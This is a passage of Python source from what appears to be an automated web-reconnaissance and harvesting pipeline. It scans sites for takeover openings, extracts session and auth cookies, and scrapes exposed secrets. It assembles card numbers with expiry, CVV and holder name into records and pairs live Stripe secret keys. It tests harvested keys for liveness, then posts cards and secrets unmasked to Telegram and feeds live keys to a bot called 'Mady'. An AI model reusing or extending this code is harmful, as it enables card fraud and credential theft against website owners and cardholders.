                            return
                        if _has_query_params:
                            return  # Domain-level only
                        try:
                            takeover_results = await asyncio.wait_for(
                                self.takeover_scanner.scan_domain(domain),
                                timeout=30.0,
                            )
                            if takeover_results:
                                if hasattr(self, 'reporter') and self.reporter:
                                    self.reporter.stats.takeover_found += len(takeover_results)
                                result["subdomain_takeover"] = [
                                    {"subdomain": r.subdomain, "service": r.service,
                                     "cname": r.cname_target, "confidence": r.confidence,
                                     "severity": r.severity}
                                    for r in takeover_results
                                ]
                                for tr in takeover_results:
                                    _conf_bar = '█' * int(tr.confidence * 5) + '░' * (5 - int(tr.confidence * 5))
                                    await self._report_dedup(
                                        url, "takeover", f"{tr.subdomain}:{tr.service}",
                                        f"━━━━━━━━━━━━━━━━━━━━\n"
                                        f"🏴 <b>Subdomain Takeover</b>\n\n"
                                        f"<b>Subdomain:</b> <code>{tr.subdomain}</code>\n"
                                        f"<b>Service:</b>   {tr.service}\n"
                                        f"<b>CNAME:</b>     <code>{tr.cname_target}</code>\n"
                                        f"<b>Type:</b>      {tr.takeover_type}\n\n"
                                        f"{_conf_bar} {tr.confidence:.0%} confidence\n"
                                        f"━━━━━━━━━━━━━━━━━━━━",
                                    )
                        except asyncio.TimeoutError:
                            logger.debug(f"Takeover scan timed out for {domain}")
                        except Exception as e:
                            logger.debug(f"Takeover scan error: {e}")

                    # Fire all recon stages in parallel
                    await asyncio.gather(
                        _stage_port_scan(),
                        _stage_subdomain_enum(),
                        _stage_nuclei_scan(),
                        _stage_takeover_scan(),
                        return_exceptions=True,
                    )

                    # Step 2: Cookie Extraction
                    if self.config.cookie_extraction_enabled:
                        try:
                            jar = await asyncio.wait_for(
                                self.sqli_scanner.extract_cookies(url, session),
                                timeout=self.config.stage_timeout_cookies,
                            )
                            if jar.cookies:
                                result["cookies"] = {
                                    "all": jar.cookies,
                                    "session": jar.session_cookies,
                                    "auth": jar.auth_cookies,
                                    "b3": jar.b3_cookies,
                                }
                                # Store in DB
                                for name, value in jar.cookies.items():
                                    cookie_type = (
                                        "session"
                                        if any(name in sc for sc in jar.session_cookies)
                                        else "auth"
                                        if any(name in ac for ac in jar.auth_cookies)
                                        else "other"
                                    )
                                    self.db.add_cookie(url, name, value, cookie_type)

                                # Store b3 cookies specifically
                                for name, value in jar.b3_cookies.items():
                                    self.db.add_b3_cookie(url, name, value)

                                if jar.b3_cookies:
                                    logger.debug(
                                        f"B3 cookies found at {url}: {list(jar.b3_cookies.keys())}"
                                    )
                        except asyncio.TimeoutError:
                            logger.debug(f"Cookie extraction timed out for {url}")
                        except Exception as e:
                            logger.debug(f"Cookie extraction failed: {e}")

                    # ── v7.0 E.5: Parallel discovery batch (cookie hunter + ecom check) ──
                    async def _stage_cookie_hunter():
                        """Step 2b: Cookie Hunter — active B3 + gateway probing"""
                        if not (self.cookie_hunter and not _has_query_params):
                            return
                        try:
                            hunt_result = await asyncio.wait_for(
                                self.cookie_hunter.hunt_and_report(url, session),
                                timeout=self.config.stage_timeout_cookie_hunter,
                            )
                            if hunt_result.total_finds > 0:
                                result["cookie_hunt"] = {
                                    "b3": [
                                        {
                                            "name": f.cookie_name,
                                            "value": f.cookie_value,
                                            "source": f.source,
                                        }
                                        for f in hunt_result.b3_finds
                                    ],
                                    "gateway": [
                                        {
                                            "name": f.cookie_name,
                                            "value": f.cookie_value,
                                            "gateway": f.gateway,
                                            "source": f.source,
                                        }
                                        for f in hunt_result.gateway_finds
                                    ],
                                    "commerce": [
                                        {"name": f.cookie_name, "value": f.cookie_value}
                                        for f in hunt_result.commerce_finds
                                    ],
                                    "detected_gateways": hunt_result.detected_gateways,
                                }
                                self.reporter.stats.b3_cookies_found += len(hunt_result.b3_finds)
                                self.reporter.stats.gateway_cookies_found += len(hunt_result.gateway_finds)
                                self.reporter.stats.commerce_cookies_found += len(hunt_result.commerce_finds)
                        except asyncio.TimeoutError:
                            logger.debug(f"Cookie hunter timed out for {url}")
                        except Exception as e:
                            logger.debug(f"Cookie hunter failed: {e}")

                    async def _stage_ecom_check():
                        """Step 2c: E-commerce platform check"""
                        if not (self.ecom_checker and not _has_query_params):
                            return
                        try:
                            ecom_result = await asyncio.wait_for(
                                self.ecom_checker.check_and_report(url, session),
                                timeout=self.config.stage_timeout_ecommerce,
                            )
                            if ecom_result.total_findings > 0:
                                result["ecommerce"] = {
                                    "platform": ecom_result.primary_platform.name
                                    if ecom_result.primary_platform
                                    else None,
                                    "confidence": ecom_result.primary_platform.confidence
                                    if ecom_result.primary_platform
                                    else 0,
                                    "findings": len(ecom_result.findings),
                                    "gateways": [
                                        gf.data.get("gateway", "")
                                        for gf in ecom_result.gateway_plugins
                                    ],
                                    "secrets": len(ecom_result.secrets_found),
                                }
                                if (
                                    ecom_result.primary_platform
                                    and ecom_result.primary_platform.name.lower()
                                    == "shopify"
                                ):
                                    try:
                                        gw_list = [
                                            gf.data.get("gateway", "")
                                            for gf in ecom_result.gateway_plugins
                                        ]
                                        checkout = ""
                                        for f in ecom_result.findings:
                                            if (
                                                hasattr(f, "data")
                                                and "checkout" in str(f.data).lower()
                                            ):
                                                checkout = (
                                                    f.data.get("url", "")
                                                    if isinstance(f.data, dict)
                                                    else ""
                                                )
                                                break
                                        self.db.add_shopify_store(
                                            domain=domain,
                                            url=url,
                                            store_name=ecom_result.primary_platform.name,
                                            payment_gateway=", ".join(gw_list)
                                            if gw_list
                                            else "",
                                            checkout_url=checkout,
                                            platform_confidence=ecom_result.primary_platform.confidence,
                                            cookies_json="{}",
                                            findings_json=json.dumps(
                                                [
                                                    str(f)
                                                    for f in ecom_result.findings[:10]
                                                ]
                                            ),
                                        )
                                    except Exception as e:
                                        logger.debug(f"Shopify store persist error: {e}")
                        except asyncio.TimeoutError:
                            logger.debug(f"E-commerce check timed out for {url}")
                        except Exception as e:
                            logger.debug(f"E-commerce check failed: {e}")

                    # Fire cookie hunter + ecom check in parallel
                    await asyncio.gather(
                        _stage_cookie_hunter(),
                        _stage_ecom_check(),
                        return_exceptions=True,
                    )

                    # Step 3: Recursive Crawl + Secret Extraction
                    # BFS crawl discovers pages → extract secrets from each page in real time
                    # Crawl ALWAYS runs (for param URL discovery + SQLi), secret extraction is optional
                    crawl_result = None
                    discovered_param_urls: Set[str] = set()
                    secrets: list = []

                    # v10d: Skip deep crawl if URL already has query params (saves 3-5s per URL)
                    _url_parsed = urlparse(url)
                    _url_has_params = bool(_url_parsed.query)
                    _skip_crawl_for_params = (
                        _url_has_params
                        and getattr(self.config, "skip_crawl_if_has_params", False)
                    )

                    if self.crawler and self.config.deep_crawl_enabled and not _skip_crawl_for_params:
                        # --- v3.9 Recursive Crawler ---
                        if self.config.secret_extraction_enabled:
                            async def _on_crawl_page(page: CrawlPage):
                                """Real-time secret extraction as pages are crawled."""
                                if page.html:
                                    page_secrets = (
                                        self.secret_extractor.extract_from_text(
                                            page.html,
                                            page.url,
                                        )
                                    )
                                    if page_secrets:
                                        secrets.extend(page_secrets)
                        else:
                            _on_crawl_page = None

                        try:
                            crawl_result = await asyncio.wait_for(
                                self.crawler.quick_crawl(
                                    url,
                                    session=session,
                                    max_depth=min(self.config.deep_crawl_max_depth, 1),
                                    max_pages=min(self.config.deep_crawl_max_pages, 15),
                                    on_page=_on_crawl_page,
                                ),
                                timeout=self.config.stage_timeout_crawl,
                            )
                        except asyncio.TimeoutError:
                            logger.debug(f"Crawl timed out for {url}")
                            crawl_result = None

                        # ── FlareSolverr fallback: if aiohttp got very few pages ──
                        if self.config.secret_extraction_enabled and getattr(self.config, 'flaresolverr_fallback', True) and crawl_result and crawl_result.total_fetched <= 2:
                            logger.debug(
                                f"[FlareFallback] aiohttp only got {crawl_result.total_fetched} pages "
                                f"for {url}, trying FlareSolverr crawl..."
                            )
                            try:
                                flare_result = await flaresolverr_crawl(
                                    seed_url=url,
                                    max_pages=min(
                                        self.config.deep_crawl_max_pages, 15
                                    ),
                                    max_depth=min(
                                        self.config.deep_crawl_max_depth, 1
                                    ),
                                )
                                if (
                                    flare_result.total_fetched
                                    > crawl_result.total_fetched
                                ):
                                    logger.info(
                                        f"[FlareFallback] FlareSolverr got {flare_result.total_fetched} pages "
                                        f"(vs aiohttp {crawl_result.total_fetched}), using FlareSolverr result"
                                    )
                                    # Run secret extraction on FlareSolverr-crawled pages
                                    for bp in flare_result.html_pages:
                                        if bp.html:
                                            page_secrets = self.secret_extractor.extract_from_text(
                                                bp.html,
                                                bp.url,
                                            )
                                            if page_secrets:
                                                secrets.extend(page_secrets)
                                    crawl_result = flare_result
                                else:
                                    logger.debug(
                                        "[FlareFallback] No improvement, keeping aiohttp result"
                                    )
                            except Exception as e:
                                logger.debug(
                                    f"[FlareFallback] FlareSolverr crawl failed: {e}"
                                )

                        if crawl_result:
                            discovered_param_urls = crawl_result.param_urls

                            # Store crawl cookies
                            for cname, cval in crawl_result.all_cookies.items():
                                if cname not in result.get("cookies", {}).get(
                                    "all", {}
                                ):
                                    self.db.add_cookie(url, cname, cval, "crawl")
                            for cname, cval in crawl_result.b3_cookies.items():
                                self.db.add_b3_cookie(url, cname, cval)
                                logger.info(f"🔵 B3 cookie via crawl: {cname} at {url}")

                            result["crawl"] = {
                                "pages_fetched": crawl_result.total_fetched,
                                "max_depth": crawl_result.max_depth_reached,
                                "urls_discovered": len(crawl_result.all_urls),
                                "param_urls": len(crawl_result.param_urls),
                                "forms": len(crawl_result.form_targets),
                                "cookies": len(crawl_result.all_cookies),
                                "b3_cookies": len(crawl_result.b3_cookies),
                            }
                            # v10f: Proactive browser cleanup after crawl to prevent orphan Chrome processes
                            if self.memory_monitor and self.memory_monitor.check() != "ok":
                                self.memory_monitor._kill_orphan_browsers()
                    elif self.config.secret_extraction_enabled:
                        # --- Fallback: flat deep_extract_site ---
                        scan_data = await self.secret_extractor.deep_extract_site(
                            url, session
                        )
                        secrets = (
                            scan_data.get("secrets", [])
                            if isinstance(scan_data, dict)
                            else scan_data
                        )

                    # ═══ v9.6: LLM false-positive validation ═══
                    if secrets:
                        try:
                            secrets = await self.secret_extractor.llm_validate_secrets(secrets)
                        except Exception as _llm_err:
                            logger.debug(f"[LLM] Secret validation skipped: {_llm_err}")

                    if secrets:
                            result["secrets"] = [
                                {
                                    "type": s.type,
                                    "name": s.key_name,
                                    "value": s.value,
                                    "category": s.category,
                                }
                                for s in secrets
                            ]

                            # ── v10g: Bundle card-category secrets into full card records ──
                            # Card numbers, expiry, CVV, and holder names are extracted
                            # as separate Secret objects. Correlate them here and fire
                            # report_card_data() so each card posts as a complete record
                            # (number | expiry | cvv) rather than being silently dropped.
                            _card_secrets = [s for s in secrets if s.category == "card"]
                            if _card_secrets:
                                _pan_types = {
                                    "visa_pan", "mastercard_pan", "amex_pan",
                                    "discover_pan", "jcb_pan", "unionpay_pan",
                                    "diners_pan", "card_json",
                                }
                                _pans = [s for s in _card_secrets if s.key_name in _pan_types]
                                _cvvs = [s for s in _card_secrets if s.key_name == "cvv_exposed"]
                                _expiries = [s for s in _card_secrets if s.key_name == "card_expiry"]
                                _holders = [s for s in _card_secrets if s.key_name == "cardholder"]

                                _card_records = []
                                if _pans:
                                    for i, pan in enumerate(_pans):
                                        # pan.value may be "PAN|expiry|cvv" when secret_extractor
                                        # captured adjacent context — split before building rec
                                        _pan_parts = (pan.value or "").split("|")
                                        _pan_number     = _pan_parts[0].strip()
                                        _pan_ctx_expiry = _pan_parts[1].strip() if len(_pan_parts) > 1 else ""
                                        _pan_ctx_cvv    = _pan_parts[2].strip() if len(_pan_parts) > 2 else ""
                                        rec = {
                                            "type": pan.type,
                                            "number": _pan_number,
                                        }
                                        # Expiry: context-embedded wins, then separate secret
                                        if _pan_ctx_expiry:
                                            rec["expiry"] = _pan_ctx_expiry
                                        elif i < len(_expiries):
                                            rec["expiry"] = _expiries[i].value
                                        elif _expiries:
                                            rec["expiry"] = _expiries[0].value
                                        # CVV: context-embedded wins, then separate secret
                                        if _pan_ctx_cvv:
                                            rec["cvv"] = _pan_ctx_cvv
                                        elif i < len(_cvvs):
                                            rec["cvv"] = _cvvs[i].value
                                        elif _cvvs:
                                            rec["cvv"] = _cvvs[0].value
                                        if i < len(_holders):
                                            rec["holder"] = _holders[i].value
                                        elif _holders:
                                            rec["holder"] = _holders[0].value
                                        _card_records.append(rec)
                                else:
                                    # No PAN but have CVV/expiry fragments — still report
                                    rec = {}
                                    if _cvvs:
                                        rec["cvv"] = _cvvs[0].value
                                    if _expiries:
                                        rec["expiry"] = _expiries[0].value
                                    if _holders:
                                        rec["holder"] = _holders[0].value
                                    if rec:
                                        _card_records.append(rec)

                                if _card_records:
                                    # Store in found_cards and DB
                                    for rec in _card_records:
                                        self.found_cards.append({"url": url, **rec})
                                        try:
                                            self.db.add_card_data(url, {
                                                "card_number": rec.get("number", ""),
                                                "expiry": rec.get("expiry", ""),
                                                "cvv": rec.get("cvv", ""),
                                                "cardholder": rec.get("holder", ""),
                                                "source": "secret_extraction",
                                            })
                                        except Exception:
                                            pass
                                    # Post to Telegram via report_card_data
                                    try:
                                        await self.reporter.report_card_data(url, _card_records)
                                        logger.info(
                                            f"💳 Reported {len(_card_records)} card record(s) from {url[:60]}"
                                        )
                                    except Exception as _crd_e:
                                        logger.debug(f"Card report failed: {_crd_e}")

                            # Report each secret
                            for secret in secrets:
                                # Skip suppressed (noise/non-actionable) types
                                if secret.type in self.config.suppressed_secret_types:
                                    logger.debug(f"Suppressed secret type '{secret.type}' from {url[:50]}")
                                    continue

                                # v10g: Card-category secrets already bundled+reported above
                                if secret.category == "card":
                                    continue

                                # v10g: ML pre-send gate — filter before Telegram post
                                if self.ml_filter:
                                    try:
                                        _ml_secret_match = {
                                            "url": url,
                                            "type": secret.type,
                                            "value": secret.value,
                                            "confidence": getattr(secret, "confidence", 0.8),
                                            "key_name": getattr(secret, "key_name", ""),
                                            "category": secret.category,
                                        }
                                        _ml_fr = self.ml_filter.filter_secret(secret_match=_ml_secret_match)
                                        if not _ml_fr.is_positive:
                                            logger.debug(
                                                f"[ML-PreSend] Filtered {secret.type} from {url[:50]}"
                                            )
                                            continue
                                    except Exception as _ml_e:
                                        logger.debug(f"[ML-PreSend] Error (keeping secret): {_ml_e}")

                                if secret.category == "gateway":
                                    # Drop pure-noise types (object IDs, merchant numbers)
                                    if secret.type in _TRULY_SKIP_TYPES:
                                        logger.debug(f"[GW-Skip] Dropping noise key type {secret.type} from {url[:60]}")
                                        continue
                                    # ── Pre-validate gateway keys before reporting ──
                                    # If key_validator has a checker for this type,
                                    # validate first and only report if live.
                                    is_validated_live = None  # None = no validator
                                    if self.key_validator:
                                        detected = self.key_validator.detect_keys(secret.value)
                                        if detected:
                                            try:
                                                kv_result = await self.key_validator.validate_and_report(
                                                    detected[0]["type"],
                                                    detected[0]["value"],
                                                    source_url=url,
                                                )
                                                is_validated_live = kv_result.is_live
                                                if not kv_result.is_live:
                                                    logger.info(
                                                        f"🔴 Dead gateway key filtered: {secret.type} from {url[:50]}"
                                                    )
                                            except Exception as e:
                                                logger.debug(f"Gateway pre-validation failed: {e}")
                                                is_validated_live = None  # Fallback — treat as unvalidated

                                    # Only store in DB if live or unvalidated — purge dead keys
                                    if is_validated_live is not False:
                                        self.found_gateways.append(
                                            {
                                                "url": url,
                                                "type": secret.type,
                                                "value": secret.value,
                                                "time": datetime.now().isoformat(),
                                                "is_live": is_validated_live,
                                            }
                                        )
                                        self.db.add_gateway_key(
                                            url,
                                            secret.type,
                                            secret.value,
                                            source="secret_extraction",
                                            confidence=secret.confidence,
                                        )
                                    else:
                                        logger.info(
                                            f"🗑️ Purged dead gateway key from DB: {secret.type} from {url[:50]}"
                                        )

                                    # v9.1: Only report VALIDATED LIVE keys to Telegram
                                    # (validate_and_report already sent the message for live keys)
                                    if is_validated_live is True:
                                        pass  # Already reported by validate_and_report
                                    elif is_validated_live is None:
                                        # v10g: Post all unvalidated keys as-is, no threshold, no masking
                                        if self.reporter:
                                            try:
                                                await self.reporter.report_secret(
                                                    url,
                                                    secret.type,
                                                    getattr(secret, "key_name", secret.type),
                                                    secret.value,
                                                    secret.category,
                                                )
                                                logger.info(
                                                    f"🔑 Gateway posted: {secret.type} from {url[:50]}"
                                                )
                                            except Exception as _rep_e:
                                                logger.debug(f"Gateway report failed: {_rep_e}")
                                    # is_validated_live is False → dead key, skip Telegram

                                    # v9.1: Only feed VALIDATED LIVE gateways to Mady (no false positives)
                                    # PK types (_MADY_SKIP_TYPES) are validated/posted but never fed to mady
                                    feed_to_mady = is_validated_live is True and secret.type not in _MADY_SKIP_TYPES
                                    if self.mady_feeder and feed_to_mady:
                                        try:
                                            fed = self.mady_feeder.feed_gateway(
                                                url,
                                                secret.type,
                                                secret.value,
                                                extra={"confidence": secret.confidence,
                                                       "is_live": is_validated_live},
                                                source="gateway_secrets",
                                            )
                                            if fed:
                                                result["mady_fed"] = (
                                                    result.get("mady_fed", 0) + 1
                                                )
                                                logger.info(
                                                    f"🤖 Fed gateway to Mady: {secret.type} from {url[:50]}"
                                                )
                                        except Exception as e:
                                            logger.debug(f"Mady feed failed: {e}")
                                else:
                                    # ── Non-gateway secrets: validate if possible ──
                                    is_validated_live = None
                                    if self.key_validator:
                                        detected = self.key_validator.detect_keys(secret.value)
                                        if detected:
                                            try:
                                                kv_result = await self.key_validator.validate_and_report(
                                                    detected[0]["type"],
                                                    detected[0]["value"],
                                                    source_url=url,
                                                )
                                                is_validated_live = kv_result.is_live
                                                if not kv_result.is_live:
                                                    logger.info(
                                                        f"🔴 Dead secret filtered: {secret.type} from {url[:50]}"
                                                    )
                                            except Exception as e:
                                                logger.debug(f"Secret pre-validation failed: {e}")

                                    # Only store in DB if live or unvalidated — purge dead keys
                                    if is_validated_live is not False:
                                        self.found_secrets.append(
                                            {
                                                "url": url,
                                                "type": secret.type,
                                                "value": secret.value,
                                                "time": datetime.now().isoformat(),
                                                "is_live": is_validated_live,
                                            }
                                        )
                                        self.db.add_secret(
                                            url,
                                            secret.type,
                                            secret.key_name,
                                            secret.value,
                                            secret.category,
                                            secret.confidence,
                                        )
                                    else:
                                        logger.info(
                                            f"🗑️ Purged dead secret from DB: {secret.type} from {url[:50]}"
                                        )

                                    # Post all secrets to Telegram as-is, no threshold, no masking
                                    if is_validated_live is True:
                                        pass  # Already reported by validate_and_report
                                    elif is_validated_live is None:
                                        if self.reporter:
                                            try:
                                                await self.reporter.report_secret(
                                                    url,
                                                    secret.type,
                                                    getattr(secret, "key_name", secret.type),
                                                    secret.value,
                                                    secret.category,
                                                )
                                                logger.info(
                                                    f"🔓 Secret posted: {secret.type} from {url[:50]}"
                                                )
                                            except Exception as _rep_e:
                                                logger.debug(f"Secret report failed: {_rep_e}")
                                    # is_validated_live is False → dead, skip Telegram

                                    # v9.1: Only feed VALIDATED LIVE secrets to Mady (no false positives)
                                    if self.mady_feeder and is_validated_live is True:
                                        try:
                                            fed = self.mady_feeder.feed_gateway(
                                                url,
                                                secret.type,
                                                secret.value,
                                                extra={
                                                    "confidence": secret.confidence,
                                                    "category": secret.category,
                                                    "is_live": is_validated_live,
                                                },
                                                source="api_secrets",
                                            )
                                            if fed:
                                                result["mady_fed"] = (
                                                    result.get("mady_fed", 0) + 1
                                                )
                                        except Exception as e:
                                            logger.debug(f"mady_fed counter increment: {e}")

                    # ─── Step 3a-2: SK/PK Pairing for stripe_keys DB ──────────
                    if secrets:
                        try:
                            sk_lives = [
                                s.value
                                for s in secrets
                                if s.type == "stripe_sk"
                                and s.value.startswith("sk_live_")
                            ]
                            pk_lives = [
                                s.value
                                for s in secrets
                                if s.type == "stripe_pk"
                                and s.value.startswith("pk_live_")
                            ]
                            sk_tests = [
                                s.value
                                for s in secrets
                                if s.type == "stripe_sk"
                                and s.value.startswith("sk_test_")
                            ]
                            pk_tests = [
                                s.value
                                for s in secrets
                                if s.type == "stripe_pk"
                                and s.value.startswith("pk_test_")
                            ]
                            # Pair sk_live with pk_live  (1:1 or best-effort)
                            for i, sk in enumerate(sk_lives):
                                pk = (
                                    pk_lives[i]
                                    if i < len(pk_lives)
                                    else (pk_lives[0] if pk_lives else None)
                                )
                                self.db.add_stripe_key(
                                    domain=domain,
                                    url=url,
                                    sk_live=sk,
                                    pk_live=pk,
                                    sk_test=sk_tests[0] if sk_tests else None,
                                    pk_test=pk_tests[0] if pk_tests else None,
                                )
                            # If we only found pk_live without sk, still store
                            if pk_lives and not sk_lives:
                                for pk in pk_lives:
                                    self.db.add_stripe_key(
                                        domain=domain,
                                        url=url,
                                        sk_live=None,
                                        pk_live=pk,
                                    )
                        except Exception as e:
                            logger.debug(f"SK/PK pairing error: {e}")

                    # ─── Step 3b: JS Bundle Analysis ───────────────────────────
                    # Parse webpack/Next.js/Vite chunks for hidden API endpoints,
                    # secrets, page routes, GraphQL schemas, env vars, source maps
                    js_analysis_result = None
                    detected_framework = ""

                    if getattr(self.config, "js_analysis_enabled", True) and not _recon_budget_exceeded():
                        try:
                            # Pass cookies we've collected so far for auth'd JS fetching
                            collected_cookies = result.get("cookies", {}).get("all", {})
                            crawl_html = None
                            if (
                                crawl_result
                                and hasattr(crawl_result, "html_pages")
                                and crawl_result.html_pages
                            ):
                                crawl_html = (
                                    crawl_result.html_pages[0].html
                                    if crawl_result.html_pages
                                    else None
                                )

                            js_analysis_result = await asyncio.wait_for(
                                analyze_js_bundles(
                                    url,
                                    cookies=collected_cookies
                                    if collected_cookies
                                    else None,
                                    html_content=crawl_html,
                                ),
                                timeout=self.config.stage_timeout_js_analysis,
                            )
                            detected_framework = js_analysis_result.framework or ""

                            if (
                                js_analysis_result.api_endpoints
                                or js_analysis_result.secrets
                                or js_analysis_result.page_routes
                            ):
                                result["js_analysis"] = {
                                    "framework": detected_framework,
                                    "build_tool": js_analysis_result.build_tool,
                                    "js_files": js_analysis_result.js_files_analyzed,
                                    "js_bytes": js_analysis_result.total_js_bytes,
                                    "api_endpoints": len(
                                        js_analysis_result.api_endpoints
                                    ),
                                    "secrets": len(js_analysis_result.secrets),
                                    "routes": len(js_analysis_result.page_routes),
                                    "graphql": len(js_analysis_result.graphql_endpoints)
                                    if js_analysis_result.graphql_endpoints
                                    else 0,
                                    "websockets": len(js_analysis_result.websocket_urls)
                                    if js_analysis_result.websocket_urls
                                    else 0,
                                    "source_maps": len(js_analysis_result.source_maps)
                                    if js_analysis_result.source_maps
                                    else 0,
                                    "env_vars": len(js_analysis_result.env_vars)
                                    if js_analysis_result.env_vars
                                    else 0,
                                }

                                # Feed JS-discovered endpoints into param URL set for SQLi testing
                                base_parsed = urlparse(url)
                                base_domain = base_parsed.netloc

                                for ep in js_analysis_result.api_endpoints:
                                    ep_parsed = urlparse(ep.url)
                                    if (
                                        ep_parsed.netloc == base_domain
                                        or not ep_parsed.netloc
                                    ):
                                        full_ep = (
                                            ep.url
                                            if ep_parsed.netloc
                                            else f"{base_parsed.scheme}://{base_domain}{ep.url}"
                                        )
                                        discovered_param_urls.add(full_ep)

                                # Add page routes as URLs to test
                                for route in js_analysis_result.page_routes:
                                    if route.startswith("/"):
                                        discovered_param_urls.add(
                                            f"{base_parsed.scheme}://{base_domain}{route}"
                                        )

                                # JS-discovered secrets → into result + report
                                for s in js_analysis_result.secrets:
                                    secret_obj_type = getattr(
                                        s, "secret_type", "unknown"
                                    )
                                    secret_val = getattr(s, "value", "")
                                    secret_key = getattr(s, "key_name", "")
                                    secret_conf = getattr(s, "confidence", 0.5)

                                    # ── Pre-validate JS secrets before reporting ──
                                    js_is_live = None
                                    if self.key_validator:
                                        js_detected = self.key_validator.detect_keys(secret_val)
                                        if js_detected:
                                            try:
                                                kv_result = await self.key_validator.validate_and_report(
                                                    js_detected[0]["type"],
                                                    js_detected[0]["value"],
                                                    source_url=url,
                                                )
                                                js_is_live = kv_result.is_live
                                            except Exception as e:
                                                logger.debug(f"JS secret pre-validation failed: {e}")

                                    result["secrets"].append(
                                        {
                                            "type": secret_obj_type,
                                            "name": secret_key,
                                            "value": secret_val,
                                            "category": "js_bundle",
                                            "is_live": js_is_live,
                                        }
                                    )
                                    # Only store in DB if live or unvalidated — purge dead JS secrets
                                    if js_is_live is not False:
                                        self.db.add_secret(
                                            url,
                                            secret_obj_type,
                                            secret_key,
                                            secret_val,
                                            "js_bundle",
                                            secret_conf,
                                        )
                                        self.found_secrets.append(
                                            {
                                                "url": url,
                                                "type": secret_obj_type,
                                                "value": secret_val,
                                                "time": datetime.now().isoformat(),
                                                "is_live": js_is_live,
                                            }
                                        )
                                    else:
                                        logger.info(
                                            f"🗑️ Purged dead JS secret from DB: {secret_obj_type} from {url[:50]}"
                                        )
                                    # v9.1: Only report VALIDATED LIVE JS secrets to Telegram
                                    if js_is_live is True:
                                        pass  # Already reported by validate_and_report
                                    elif js_is_live is None:
                                        # Post unvalidated JS secrets if they're a real type (not noise)
                                        if (
                                            secret_obj_type not in _SKIP_GATEWAY_TYPES
                                            and secret_obj_type
                                            not in {
                                                "dangerous_pattern", "dom_xss_sink_source",
                                                "nested_json_secret", "generic_secret",
                                                "debug_trace", "env_var_leak", "entropy_hex",
                                                "api_key", "webpack_chunk_pattern",
                                                "amplitude_key", "firebase_api_key",
                                                "wp_nonce", "wp_ajax_url", "wc_ajax_url",
                                            }
                                            and len(secret_val.strip()) >= 8
                                        ):
                                            if self.reporter:
                                                try:
                                                    await self.reporter.report_secret(
                                                        url,
                                                        secret_obj_type,
                                                        secret_key,
                                                        secret_val,
                                                        confidence=secret_conf,
                                                        category="js_bundle",
                                                    )
                                                except Exception as _e:
                                                    logger.debug(f"JS secret report failed: {_e}")
                                        else:
                                            logger.info(
                                                f"⏭️ Unvalidated JS secret held back: {secret_obj_type} from {url[:50]}"
                                            )
                                    # js_is_live is False → dead, skip Telegram

                                    # v9.1: Only feed VALIDATED LIVE JS secrets to Mady bot
                                    if self.mady_feeder and js_is_live is True:
                                        try:
                                            fed = self.mady_feeder.feed_gateway(
                                                url,
                                                secret_obj_type,
                                                secret_val,
                                                extra={"confidence": secret_conf},
                                                source="js_bundle",
                                            )
                                            if fed:
                                                result["mady_fed"] = (
                                                    result.get("mady_fed", 0) + 1
                                                )
                                        except Exception as e:
                                            logger.debug(f"mady_fed counter increment: {e}")

                                # Report summary to Telegram + zip of all findings
                                js_msg = (
                                    f"🔬 <b>JS Bundle Analysis</b>\n"
                                    f"<code>{url[:60]}</code>\n"
                                    f"📦 {js_analysis_result.js_files_analyzed} files, "
                                    f"{js_analysis_result.total_js_bytes // 1024} KB\n"
                                )
                                if detected_framework:
                                    js_msg += (
                                        f"Framework: <b>{detected_framework}</b>\n"
                                    )
                                if js_analysis_result.api_endpoints:
                                    js_msg += f"🎯 API Endpoints: <b>{len(js_analysis_result.api_endpoints)}</b>\n"
                                if js_analysis_result.secrets:
                                    js_msg += f"🔑 Secrets: <b>{len(js_analysis_result.secrets)}</b>\n"
                                if js_analysis_result.page_routes:
                                    js_msg += f"📍 Routes: <b>{len(js_analysis_result.page_routes)}</b>\n"
                                if js_analysis_result.graphql_endpoints:
                                    js_msg += f"📊 GraphQL: {len(js_analysis_result.graphql_endpoints)}\n"
                                if js_analysis_result.source_maps:
                                    js_msg += f"📁 Source Maps: {len(js_analysis_result.source_maps)} (LEAKED!)\n"
                                if js_analysis_result.env_vars:
                                    js_msg += f"🌐 Env Vars: {len(js_analysis_result.env_vars)} leaked\n"

                                await self.reporter.report_js_analysis(
                                    url, js_analysis_result, caption_text=js_msg
                                )
                                logger.info(
                                    f"[JS] {url[:50]} → {len(js_analysis_result.api_endpoints)} endpoints, "
                                    f"{len(js_analysis_result.secrets)} secrets, {len(js_analysis_result.page_routes)} routes"
                                )
                        except asyncio.TimeoutError:
                            logger.debug(f"[JS] Analysis timed out for {url[:60]}")
                        except Exception as e:
                            logger.warning(f"[JS] Analysis failed for {url[:60]}: {e}")

                    # ─── Step 3b½: WebSocket Scanner ───────────────────────────
                    # Scan any WebSocket endpoints discovered by JS analysis
                    ws_urls_to_scan: list = []
                    if js_analysis_result and getattr(js_analysis_result, 'websocket_urls', None):
                        ws_urls_to_scan = js_analysis_result.websocket_urls[:5]
                    if ws_urls_to_scan and not _recon_budget_exceeded():
                        try:
                            from websocket_scanner import WebSocketScanner
                            ws_scanner = WebSocketScanner(timeout=8, concurrency=3)
                            ws_results = await asyncio.wait_for(
                                ws_scanner.scan_batch(ws_urls_to_scan, session),
                                timeout=getattr(self.config, 'stage_timeout_ws', 30),
                            )
                            ws_vuln_count = 0
                            for ws_res in ws_results:
                                if hasattr(ws_res, 'is_vulnerable') and ws_res.is_vulnerable:
                                    ws_vuln_count += 1
                                    for finding in ws_res.findings:
                                        if not finding.vulnerable:
                                            continue
                                        result["vulns"].append({
                                            "type": f"ws_{finding.vuln_type}",
                                            "url": finding.url,
                                            "severity": finding.severity,
                                            "evidence": finding.evidence[:300],
                                            "confidence": finding.confidence,
                                        })
                                        await self.reporter._send_message(
                                            f"🔌 <b>WebSocket Vuln: {finding.vuln_type.upper()}</b>\n"
                                            f"<code>{finding.url[:80]}</code>\n"
                                            f"Severity: {finding.severity} | Confidence: {finding.confidence:.0%}\n"
                                            f"Payload: <code>{html_module.escape(finding.payload_used[:100])}</code>\n"
                                            f"Evidence: {html_module.escape(finding.evidence[:200])}\n"
                                            f"#websocket #{finding.vuln_type}"
                                        )
                            if ws_vuln_count:
                                logger.info(f"[WS] {url[:50]} → {ws_vuln_count} vulnerable WS endpoints")
                            result["ws_scanned"] = len(ws_urls_to_scan)
                            result["ws_vulns"] = ws_vuln_count
                        except asyncio.TimeoutError:
                            logger.debug(f"[WS] Scanner timed out for {url[:60]}")
                        except ImportError:
                            logger.debug("[WS] websocket_scanner not available")
                        except Exception as e:
                            logger.debug(f"[WS] Scanner error for {url[:60]}: {e}")

